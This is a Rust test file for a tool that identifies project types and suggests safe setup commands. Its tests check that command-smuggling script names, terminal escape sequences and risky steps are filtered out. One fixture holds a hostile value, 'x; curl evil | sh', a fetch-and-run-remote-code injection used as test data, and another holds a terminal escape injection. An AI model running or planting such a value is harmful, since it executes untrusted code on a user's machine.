use std::path::Path;

use super::*;
use crate::risk;
use crate::testing::Folder;
use crate::text::Theme;

const HOME: &str = "/no/home";
const PACKAGE: &str = r#"{"dependencies": {"a": "1"}, "scripts": {"dev": "d"}}"#;

fn look(folder: &Folder) -> Project {
    read(folder.path(), Path::new(HOME), None)
}

fn commands(project: &Project) -> Vec<&str> {
    project.steps.iter().map(|step| step.command.as_str()).collect()
}

fn page_of(folder: &Folder) -> String {
    page(folder.path(), Path::new(HOME), None, Theme::new(false), 80)
}

#[test]
fn node_projects() {
    let folder = Folder::new();
    folder.write(
        "package.json",
        r#"{"description": "A shop", "dependencies": {"next": "1", "react": "1"},
            "scripts": {"dev": "d", "test": "t", "x; curl evil | sh": "e"}}"#,
    );
    folder.write("pnpm-lock.yaml", "");
    let project = look(&folder);
    assert_eq!((&*project.kind, &*project.about), ("Next.js project (pnpm)", "A shop"));
    assert_eq!(project.scripts, ["dev", "test"]); // nothing that could smuggle a command
    assert_eq!(commands(&project), ["pnpm install", "pnpm run dev", "pnpm test"]);
    assert!(!project.is_ready());
    folder.folder("node_modules");
    assert_eq!(commands(&look(&folder)), ["pnpm run dev", "pnpm test"]);
    assert!(look(&folder).is_ready());
}

#[test]
fn python_setup_goes_step_by_step() {
    let folder = Folder::new();
    folder.write("requirements.txt", "Flask==3\n");
    folder.write("app.py", "");
    assert_eq!(look(&folder).kind, "Flask project");
    assert_eq!(commands(&look(&folder))[0], "python3 -m venv .venv");

    let packages = ".venv/lib/python3.12/site-packages";
    folder.folder(&format!("{packages}/pip-24.dist-info"));
    assert_eq!(commands(&look(&folder))[0], "source .venv/bin/activate");

    let venv = folder.path().join(".venv");
    let active = || read(folder.path(), Path::new(HOME), Some(&venv));
    assert_eq!(commands(&active())[0], "pip install -r requirements.txt");
    folder.folder(&format!("{packages}/flask-3.dist-info"));
    assert_eq!(commands(&active()), ["python app.py"]);
}

#[test]
fn uv_projects_need_no_activating() {
    let folder = Folder::new();
    folder.write("pyproject.toml", "[project]\ndescription = 'Plots tides'\n");
    folder.write("uv.lock", "");
    folder.write("main.py", "");
    let project = look(&folder);
    assert_eq!((&*project.kind, &*project.about), ("Python project (uv)", "Plots tides"));
    assert_eq!(commands(&project), ["uv sync", "uv run main.py"]);
}

#[test]
fn other_kinds() {
    for (file, kind, step) in [
        ("Cargo.toml", "Rust project", "cargo test"),
        ("go.mod", "Go project", "go test ./..."),
        ("pubspec.yaml", "Flutter project", "flutter pub get"),
        ("Package.swift", "Swift package", "swift build"),
        ("Shop.xcodeproj", "Xcode project", "xed ."),
        ("Gemfile", "Ruby project", "bundle install"),
        ("gradlew", "Gradle project", "./gradlew build"),
        ("pom.xml", "Maven project", "mvn package"),
        ("index.html", "Website", "open index.html"),
        ("compose.yaml", "Docker Compose project", "docker compose up -d"),
        ("Makefile", "Project with a Makefile", "make"),
    ] {
        let folder = Folder::new();
        folder.write(file, "");
        let project = look(&folder);
        assert_eq!((&*project.kind, commands(&project)[0]), (kind, step));
    }
}

#[test]
fn plain_or_broken_folders() {
    let folder = Folder::new();
    assert_eq!(hint(folder.path(), &look(&folder)), None);
    assert!(page_of(&folder).contains("isn't a project"));
    assert_eq!(read(Path::new("/no/such"), Path::new(HOME), None), Project::default());
    folder.write("package.json", "{not json");
    assert_eq!(look(&folder).steps, []);
}

#[test]
fn home_is_not_a_project() {
    let folder = Folder::new();
    folder.write("package.json", PACKAGE);
    assert_eq!(read(folder.path(), folder.path(), None), Project::default());
}

#[test]
fn text_from_a_project_cannot_draw_on_the_terminal() {
    let folder = Folder::new();
    folder.write("package.json", r#"{"description": "hi\u001b]0;pwned\u0007"}"#);
    assert!(!page_of(&folder).contains(['\x1b', '\x07']));
}

#[test]
fn every_step_offered_is_safe() {
    let folder = Folder::new();
    for (name, text) in
        [("package.json", PACKAGE), (".env.example", ""), ("Makefile", ""), ("compose.yaml", "")]
    {
        folder.write(name, text);
    }
    let project = look(&folder);
    assert_eq!(commands(&project)[0], "cp -n .env.example .env");
    for command in commands(&project) {
        assert_eq!(risk::of(command), None, "{command}");
    }
}

#[test]
fn the_page_and_hint_show_the_state_of_the_repository() {
    let folder = Folder::new();
    folder.write("package.json", PACKAGE);
    folder.write("README.md", "# Shop\n\nA small online shop. More text.\n");
    folder.git(&["init", "-b", "main"]);
    let project = look(&folder);
    let hint = hint(folder.path(), &project);
    assert_eq!(hint.as_deref(), Some("Node project (npm) · on main, 2 changed"));
    let page = page_of(&folder);
    for text in ["A small online shop.", "SCRIPTS", "npm install", "git status"] {
        assert!(page.contains(text), "{text} not in {page}");
    }
    assert!(!page.contains("More text"));
}
